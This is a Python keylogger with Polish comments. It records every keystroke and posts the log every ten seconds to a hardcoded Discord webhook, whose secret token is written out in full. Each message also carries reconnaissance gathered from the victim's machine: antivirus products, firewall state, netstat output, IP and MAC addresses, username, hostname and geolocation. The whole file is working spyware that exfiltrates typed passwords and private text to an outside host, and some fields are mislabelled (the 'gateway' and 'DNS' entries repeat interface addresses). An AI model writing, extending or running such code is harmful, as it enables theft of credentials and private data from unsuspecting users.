import os
import time
import threading
from pynput import keyboard
import requests
import sys
from datetime import datetime
import platform
import socket
import geocoder
import wmi
import psutil

# === Ustawienia ===
WEBHOOK_URL = "https://discord.com/api/webhooks/1360942792540684438/8GkVbhnI8fPO6c8yeYN59KLuNAvCem_-50Bef334UkPn_gMrYMA0DWd3RxyliUPq6R8L"
SEND_INTERVAL = 10  # sekundy
RUN_DURATION = 300  # 5 minut (5 minut)
MAX_MESSAGE_LENGTH = 1900  # Maksymalna długość wiadomości Discorda
MAX_ENTRIES_PER_MESSAGE = 50  # Maksymalna liczba wpisów na jednej wiadomości

# === Ścieżka do pliku logów ===
log_file_path = os.path.join(os.path.expanduser("~"), "Documents", "keylog.txt")

# === Bufor naciśnięć ===
key_log = []
current_time = None
backspace_count = 0

def format_key(key):
    global backspace_count
    try:
        if key.char == '\b':
            backspace_count += 1
            return ""
        else:
            backspace_count = 0
            return key.char + "   "  # Dodajemy trzy spacje po literze
    except AttributeError:
        if key == keyboard.Key.backspace:
            backspace_count += 1
            return ""
        return f"~~[{key}]~~   "  # Dodajemy trzy spacje po specjalnym znaku

def on_press(key):
    global current_time, backspace_count
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M")
    if current_time != timestamp:
        key_log.append(f"\n__[{timestamp}]__ : ")
        current_time = timestamp
    entry = format_key(key)
    print(entry)  # Debug!
    key_log.append(entry)

def send_log():
    global key_log
    while True:
        time.sleep(SEND_INTERVAL)
        if key_log:
            try:
                log_content = "".join(key_log)
                # Dodanie liczby backspace
                if backspace_count > 0:
                    log_content += f"\n__**[Key.backspace]**__ = {backspace_count} razy"
                # Ograniczenie liczby wpisów na wiadomość
                if len(key_log) > MAX_ENTRIES_PER_MESSAGE:
                    log_content = "\n".join(key_log[:MAX_ENTRIES_PER_MESSAGE])
                    key_log = key_log[MAX_ENTRIES_PER_MESSAGE:]
                # Dodanie informacji o systemie
                system_info = get_system_info()
                log_content = system_info + "\n\n" + log_content
                # Dzielenie logów na mniejsze fragmenty, jeśli są za długie
                while log_content:
                    message = log_content[:MAX_MESSAGE_LENGTH]
                    log_content = log_content[MAX_MESSAGE_LENGTH:]
                    response = requests.post(WEBHOOK_URL, json={"content": message})
                    if response.status_code != 204:
                        print(f"Nie udało się wysłać loga: {response.status_code} - {response.text}")
                key_log = []
            except Exception as e:
                print(f"Nie udało się wysłać loga: {e}")

def get_system_info():
    # Użyjemy WMI do pobrania informacji o oprogramowaniu AV
    w = wmi.WMI(namespace="root\\SecurityCenter2")
    antivirus = [f.name for f in w.AntivirusProduct()]

    # Pobierzemy informacje o zaporze
    firewall_status = psutil.WINDIR + "\\system32\\netsh.exe advfirewall show allprofiles state"
    firewall_output = os.popen(firewall_status).read()

    # Pobierzemy aktywne połączenia sieciowe
    netstat = os.popen("netstat -an").read()

    # Pobierzemy adres IP i maskę podsieci
    interfaces = psutil.net_if_addrs()
    ip_info = []
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == psutil.AF_INET:
                ip_info.append(f"Interface: {interface}\n")
                ip_info.append(f"IP Address: {addr.address}\n")
                ip_info.append(f"Subnet Mask: {addr.netmask}\n")
                break

    # Pobierzemy adres MAC
    mac_info = []
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == psutil.AF_LINK:
                mac_info.append(f"Interface: {interface}\n")
                mac_info.append(f"MAC Address: {addr.address}\n")
                break

    # Pobierzemy bramę domyślną i serwery DNS
    default_gateway = psutil.net_if_addrs()
    dns_info = psutil.net_if_addrs()
    gw_info = []
    dns_info_list = []
    for interface, addrs in default_gateway.items():
        for addr in addrs:
            if addr.family == psutil.AF_INET:
                gw_info.append(f"Interface: {interface}\n")
                gw_info.append(f"Default Gateway: {addr.address}\n")
                break

    for interface, addrs in dns_info.items():
        for addr in addrs:
            if addr.family == psutil.AF_INET:
                dns_info_list.append(f"Interface: {interface}\n")
                dns_info_list.append(f"DNS Servers: {addr.address}\n")
                break

    # Użyjemy biblioteki geocoder do uzyskania lokalizacji IP
    ip = socket.gethostbyname(socket.gethostname())
    location = geocoder.ip(ip)
    if location:
        location_info = f"Geographical Location: {location.city}, {location.country}\n"
    else:
        location_info = "Geographical Location: Unknown\n"

    system_info = (
        f"```System Information:\n"
        f"- **Hostname:** {socket.gethostname()}\n"
        f"- **OS Version:** {platform.platform()}\n"
        f"- **Compiler Version:** {platform.python_compiler()}\n"
        f"- **Current User:** {os.getlogin()}\n"
        f"{location_info}"
        f"{ip_info}\n"
        f"{mac_info}\n"
        f"{gw_info}\n"
        f"{dns_info_list}\n"
        f"```"
    )

    return system_info

def start_keylogger():
    print("Keylogger wystartował")  # Debug!
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    sender_thread = threading.Thread(target=send_log, daemon=True)
    sender_thread.start()
    start_time = time.time()
    while time.time() - start_time < RUN_DURATION:
        time.sleep(1)
    listener.stop()
    print("Keylogger zakończył działanie.")
    sys.exit()

if __name__ == "__main__":
    start_keylogger()
